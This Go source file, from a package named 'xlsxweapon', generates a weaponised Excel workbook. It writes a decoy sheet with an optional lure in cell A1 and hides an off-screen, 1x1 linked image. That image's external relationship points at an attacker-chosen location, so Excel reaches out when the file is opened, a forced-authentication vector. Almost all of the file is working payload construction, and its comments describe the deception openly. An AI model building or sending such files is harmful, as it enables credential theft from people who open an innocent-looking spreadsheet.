package xlsxweapon

import (
	"encoding/xml"
	"strings"
)

// Minimal-but-valid OOXML parts for a single-sheet workbook that Excel opens
// without a repair prompt, plus the planted external linked-image drawing.
//
// The forced-auth vector is entirely in drawingRelsXML: an image relationship
// with TargetMode="External" pointing at the attacker location, referenced by
// drawing1.xml via <a:blip r:link="rId1"/>.

const xmlHeader = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>` + "\n"

const contentTypesXML = xmlHeader +
	`<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
	`<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>` +
	`<Default Extension="xml" ContentType="application/xml"/>` +
	`<Default Extension="png" ContentType="image/png"/>` +
	`<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>` +
	`<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>` +
	`<Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>` +
	`<Override PartName="/xl/drawings/drawing1.xml" ContentType="application/vnd.openxmlformats-officedocument.drawing+xml"/>` +
	`<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>` +
	`<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>` +
	`</Types>`

const rootRelsXML = xmlHeader +
	`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
	`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>` +
	`<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>` +
	`<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/extended-properties" Target="docProps/app.xml"/>` +
	`</Relationships>`

const coreXML = xmlHeader +
	`<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" ` +
	`xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" ` +
	`xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">` +
	`<dc:creator>Excel</dc:creator><cp:lastModifiedBy>Excel</cp:lastModifiedBy>` +
	`</cp:coreProperties>`

const appXML = xmlHeader +
	`<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties" ` +
	`xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">` +
	`<Application>Microsoft Excel</Application></Properties>`

// workbookXML declares one sheet with the operator's decoy name.
func workbookXML(sheetName string) string {
	return xmlHeader +
		`<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" ` +
		`xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">` +
		`<sheets><sheet name="` + xmlAttr(sheetTabName(sheetName)) + `" sheetId="1" r:id="rId1"/></sheets>` +
		`</workbook>`
}

const workbookRelsXML = xmlHeader +
	`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
	`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>` +
	`<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>` +
	`</Relationships>`

const stylesXML = xmlHeader +
	`<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">` +
	`<fonts count="1"><font><sz val="11"/><name val="Calibri"/></font></fonts>` +
	`<fills count="2"><fill><patternFill patternType="none"/></fill>` +
	`<fill><patternFill patternType="gray125"/></fill></fills>` +
	`<borders count="1"><border><left/><right/><top/><bottom/><diagonal/></border></borders>` +
	`<cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>` +
	`<cellXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/></cellXfs>` +
	`<cellStyles count="1"><cellStyle name="Normal" xfId="0" builtinId="0"/></cellStyles>` +
	`</styleSheet>`

// sheetXML renders the decoy worksheet. An optional A1 lure string is written
// as an inlineStr (no shared-strings part needed). The <drawing> element wires
// the linked image via the sheet relationship.
func sheetXML(lure string) string {
	var sb strings.Builder
	sb.WriteString(xmlHeader)
	sb.WriteString(`<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" `)
	sb.WriteString(`xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">`)
	sb.WriteString(`<dimension ref="A1"/>`)
	sb.WriteString(`<sheetViews><sheetView workbookViewId="0"/></sheetViews>`)
	sb.WriteString(`<sheetFormatPr defaultRowHeight="15"/>`)
	sb.WriteString(`<sheetData>`)
	if strings.TrimSpace(lure) != "" {
		sb.WriteString(`<row r="1"><c r="A1" t="inlineStr"><is><t xml:space="preserve">`)
		sb.WriteString(xmlText(lure))
		sb.WriteString(`</t></is></c></row>`)
	}
	sb.WriteString(`</sheetData>`)
	sb.WriteString(`<drawing r:id="rId1"/>`)
	sb.WriteString(`</worksheet>`)
	return sb.String()
}

const sheetRelsXML = xmlHeader +
	`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
	`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/drawing" Target="../drawings/drawing1.xml"/>` +
	`</Relationships>`

// drawingXML anchors an off-screen linked picture far from the used range so
// the decoy sheet looks clean. The blip references the EXTERNAL relationship
// (r:link, not r:embed) — that is what makes Excel reach out on open.
const drawingXML = xmlHeader +
	`<xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing" ` +
	`xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" ` +
	`xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">` +
	`<xdr:twoCellAnchor editAs="oneCell">` +
	`<xdr:from><xdr:col>50</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>200</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from>` +
	`<xdr:to><xdr:col>51</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>201</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:to>` +
	`<xdr:pic>` +
	`<xdr:nvPicPr><xdr:cNvPr id="2" name="Picture 1"/><xdr:cNvPicPr/></xdr:nvPicPr>` +
	`<xdr:blipFill><a:blip r:link="rId1"/><a:stretch><a:fillRect/></a:stretch></xdr:blipFill>` +
	`<xdr:spPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="9525" cy="9525"/></a:xfrm>` +
	`<a:prstGeom prst="rect"><a:avLst/></a:prstGeom></xdr:spPr>` +
	`</xdr:pic><xdr:clientData/></xdr:twoCellAnchor></xdr:wsDr>`

// drawingRelsXML carries the forced-auth external image relationship.
func drawingRelsXML(target string) string {
	return xmlHeader +
		`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" ` +
		`Target="` + xmlAttr(target) + `" TargetMode="External"/>` +
		`</Relationships>`
}

// sheetTabName clamps to Excel's 31-char sheet-name limit and strips the
// characters Excel forbids in a tab name.
func sheetTabName(s string) string {
	s = strings.TrimSpace(s)
	s = strings.NewReplacer(`\`, "", "/", "", "?", "", "*", "", "[", "", "]", "", ":", "").Replace(s)
	if s == "" {
		s = "Sheet1"
	}
	if r := []rune(s); len(r) > 31 {
		s = string(r[:31])
	}
	return s
}

// xmlAttr / xmlText escape a value for an XML attribute / text node.
func xmlAttr(s string) string {
	var b strings.Builder
	_ = xml.EscapeText(&b, []byte(s))
	return b.String()
}

func xmlText(s string) string { return xmlAttr(s) }
